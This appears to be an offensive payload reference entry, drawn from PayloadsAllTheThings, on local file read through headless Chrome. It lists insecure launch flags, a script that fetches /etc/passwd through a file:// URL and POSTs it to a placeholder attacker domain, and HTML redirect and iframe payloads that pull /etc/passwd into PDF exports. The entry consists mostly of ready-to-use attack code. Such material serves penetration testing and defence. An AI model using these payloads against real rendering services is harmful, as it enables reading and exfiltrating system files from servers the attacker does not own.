---
id: patt-headless-browser-local-file-read
name: Headless Browser — Local File Read
description: If the target is launched with the `--allow-file-access` option
tags: [web, payloadsallthethings, headless, puppeteer, phantomjs]
stage: search
domain: [web]
phase: expert
source: payloadsallthethings:Headless Browser/README.md
---

## Local File Read

### Insecure Flags

If the target is launched with the `--allow-file-access` option

```ps1
google-chrome-stable --disable-gpu --headless=new --no-sandbox --no-first-run --disable-web-security -–allow-file-access-from-files --allow-file-access --allow-cross-origin-auth-prompt --user-data-dir
```

Since the file access is allowed, an atacker can create and expose an HTML file which captures the content of the `/etc/passwd` file.

```js
<script>
  async function getFlag(){
    response = await fetch("file:///etc/passwd");
    flag = await response.text();
  fetch("https://[ATTACKER.DOMAIN.TLD]/", { method: "POST", body: flag})
  };
  getFlag();
</script>
```

### PDF Rendering

Consider a scenario where a headless browser captures a copy of a webpage and exports it to PDF, while the attacker has control over the URL being processed.

Target: `google-chrome-stable --headless[=(new|old)] --print-to-pdf https://site/file.html`

* Javascript Redirect

    ```html
    <html>
        <body>
            <script>
                window.location="/etc/passwd"
            </script>
        </body>
    </html>
    ```

* Iframe

    ```html
    <html>
        <body>
            <iframe src="/etc/passwd" height="640" width="640"></iframe>
        </body>
    </html>
    ```
